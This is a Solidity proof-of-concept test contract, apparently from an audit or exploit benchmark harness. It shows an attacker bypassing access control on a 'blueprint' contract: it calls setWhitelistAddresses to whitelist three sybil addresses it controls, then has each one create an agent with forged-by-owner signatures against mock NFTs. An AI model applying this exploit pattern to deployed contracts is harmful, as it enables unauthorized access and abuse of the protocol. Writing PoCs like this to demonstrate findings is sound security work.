// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9106_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        (address[] memory sybils, uint256[] memory pks) = _makeSybils(3);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("setWhitelistAddresses(address[])")), sybils
        );
        bool ok = _bypass("attackerWhitelists", address(blueprint), data);
        assertTrue(ok, "attacker could not whitelist");

        for (uint256 i = 0; i < sybils.length; i++) {
            assertTrue(blueprint.isWhitelistUser(sybils[i]), "sybil not whitelisted");
        }

        for (uint256 i = 0; i < sybils.length; i++) {
            _createAgentWithSig(nft, sybils[i], pks[i], i);
        }
    }

    function _makeSybils(uint256 n) internal returns (address[] memory sybils, uint256[] memory pks) {
        sybils = new address[](n);
        pks = new uint256[](n);
        for (uint256 i = 0; i < n; i++) {
            pks[i] = 0xA11CE + i;
            sybils[i] = vm.addr(pks[i]);
            _attacker(sybils[i]);
        }
    }

    function _createAgentWithSig(MockERC721 nft, address sybil, uint256 pk, uint256 idx) internal {
        uint256 tokenId = idx + 1;
        nft.mint(sybil, tokenId);
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 pid = keccak256(abi.encodePacked("project", idx));
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(sybil);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, base64Proposal, address(0), serverURL, tokenId, sig);
    }
}
